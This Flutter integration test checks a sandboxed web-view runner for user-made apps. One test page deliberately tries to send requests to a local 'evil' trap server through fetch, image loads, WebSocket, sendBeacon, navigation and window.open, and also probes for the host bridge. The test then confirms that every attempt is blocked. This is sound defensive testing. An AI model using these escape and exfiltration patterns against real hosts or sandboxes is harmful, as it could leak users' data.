// Runs made apps in the device's own web engine. Use an emulator, never a phone with your Ember on it: the test
// installs over the app and removes it, with its data, when it is done.
//   flutter test integration_test/made_web_test.dart -d emulator-5580
import 'dart:io';

import 'package:drift/drift.dart' show Value;
import 'package:drift/native.dart';
import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:hub/apps/ai/hub_agent.dart';
import 'package:hub/apps/made/made_bridge.dart';
import 'package:hub/apps/made/made_model.dart';
import 'package:hub/apps/made/made_runner.dart';
import 'package:hub/core/db/database.dart';
import 'package:hub/core/settings.dart';
import 'package:hub/core/theme.dart';
import 'package:integration_test/integration_test.dart';

String _page(String script, {String body = '<p id="out">-</p><button id="go">Go</button>'}) =>
    '<title>T</title></head><body>$body<script>$script</script></body></html>';

class _Screen implements MadeScreen {
  final said = <String>[];
  @override
  void toast(String text) => said.add(text);
  @override
  void haptic() {}
  @override
  Future<void> copy(String text) async {}
  @override
  Future<bool> confirm(String text, {required String yes, required bool danger}) async => true;
  @override
  Future<String?> prompt(String text, {required String value, required bool number}) async => value;
  @override
  Future<bool> openLink(Uri url) async => false;
  @override
  Future<bool> propose(AgentAction action) async => true;
}

void main() {
  IntegrationTestWidgetsFlutterBinding.ensureInitialized();
  final runner = WebMadeRunner();
  late AppDatabase db;
  late AppSettings settings;

  setUp(() async {
    db = AppDatabase(NativeDatabase.memory());
    settings = AppSettings(db);
    await settings.load();
  });
  tearDown(() => db.close());

  Future<List<String>> tryOut(String html) => runner.tryOut(db: db, settings: settings, uid: 'a', html: html);
  Future<void> add(String html, {int refresh = 0}) => db.addMadeApp(
    MadeAppsCompanion.insert(
      uid: 'a',
      name: 'Test',
      color: 0xFF1F9D6B,
      html: Value(html),
      refreshMinutes: Value(refresh),
    ),
  );

  testWidgets('the trial passes a good page and finds what is wrong with bad ones', (tester) async {
    await tester.runAsync(() async {
      expect(
        await tryOut(
          _page(
            "const c = ember.collection('x'); go.onclick = () => { c.add({n: 1}); out.textContent = c.list().length; };",
          ),
        ),
        isEmpty,
      );
      expect((await tryOut(_page('go.onclick = () => nope();'))).join(), contains('nope'));
      expect((await tryOut(_page('missing.call();'))).join(), contains('missing'));
      expect((await tryOut(_page('', body: ''))).join(), contains('empty'));
      // A page that hangs is given up on, and the next one still runs.
      expect((await tryOut(_page('for (;;) {}'))).join(), contains('loop'));
      expect(await tryOut(_page('out.textContent = 1;')), isEmpty);
    });
  }, timeout: const Timeout(Duration(minutes: 4)));

  testWidgets('a page shows, saves, hears about outside changes and cannot reach the network', (tester) async {
    final hits = <String>[];
    final trap = (await tester.runAsync(() => HttpServer.bind(InternetAddress.loopbackIPv4, 0)))!;
    trap.listen((r) {
      hits.add(r.uri.path);
      r.response
        ..headers.add('access-control-allow-origin', '*')
        ..write('ok');
      r.response.close();
    });
    final evil = 'http://127.0.0.1:${trap.port}';
    await tester.runAsync(
      () => add(
        _page('''
          ember.store.set('opened', ember.store.get('opened', 0) + 1);
          ember.status('hello');
          ember.onChange(() => ember.toast('outside ' + ember.store.get('word', '')));
          ember.fetch('https://example.com/').catch((e) => ember.toast('refused: ' + e.message));
          fetch('$evil/fetch').catch(() => {});
          new Image().src = '$evil/image';
          try { new WebSocket('ws://127.0.0.1:${trap.port}/ws'); } catch (e) {}
          try { navigator.sendBeacon('$evil/beacon', 'x'); } catch (e) {}
          try { top.location.href = '$evil/top'; } catch (e) {}
          try { window.open('$evil/open'); } catch (e) {}
          try { ember.toast('bridge ' + typeof window.flutter_inappwebview + ' ' + typeof parent.emberOpen); }
          catch (e) { ember.toast('parent closed'); }
          setTimeout(() => { location.href = '$evil/self'; }, 1500);
        '''),
      ),
    );
    final app = (await tester.runAsync(() => db.madeApp('a')))!;
    final screen = _Screen();
    final bridge = MadeBridge(db: db, settings: settings, uid: 'a', screen: screen);
    await tester.pumpWidget(
      MaterialApp(
        theme: ThemeData(extensions: const [Palette.light]),
        home: Scaffold(
          body: runner.view(app: app, bridge: bridge),
        ),
      ),
    );
    Future<void> until(bool Function() done) async {
      for (var i = 0; i < 100 && !done(); i++) {
        await tester.runAsync(() => Future<void>.delayed(const Duration(milliseconds: 100)));
        await tester.pump();
      }
    }

    await until(() => bridge.ready.isCompleted);
    expect(bridge.ready.isCompleted, isTrue);
    expect(await tester.runAsync(() => db.madeValues('a')), {'opened': 1});
    expect(await tester.runAsync(() => db.watchMadeStatus().first), {'a': 'hello'});
    await until(() => screen.said.length >= 2);
    expect(screen.said.join(' | '), contains('refused: example.com is not allowed'));
    expect(screen.said.join(' | '), contains('parent closed'));
    await tester.runAsync(() => db.setMadeValue('a', 'word', 'hi'));
    await until(() => screen.said.contains('outside hi'));
    expect(screen.said, contains('outside hi'));
    // Long enough for the page's last attempt to leave.
    await tester.runAsync(() => Future<void>.delayed(const Duration(seconds: 3)));
    await tester.pump();
    expect(hits, isEmpty);
    // The trap does work, so silence above means blocked.
    await tester.runAsync(() async {
      final c = HttpClient();
      await (await c.getUrl(Uri.parse('$evil/control'))).close();
      c.close();
    });
    expect(hits, ['/control']);
    await tester.pumpWidget(const SizedBox());
    await tester.runAsync(() => trap.close(force: true));
  }, timeout: const Timeout(Duration(minutes: 2)));

  testWidgets('an update runs out of sight and saves', (tester) async {
    await tester.runAsync(() async {
      await add(
        _page("ember.onRefresh(async () => { ember.store.set('n', 7); ember.status('fresh'); });"),
        refresh: 60,
      );
      expect(await runner.refresh(db: db, settings: settings, app: (await db.madeApp('a'))!), isTrue);
      expect(await db.madeValues('a'), {'n': 7});
      expect(await db.watchMadeStatus().first, {'a': 'fresh'});
    });
  }, timeout: const Timeout(Duration(minutes: 2)));
}
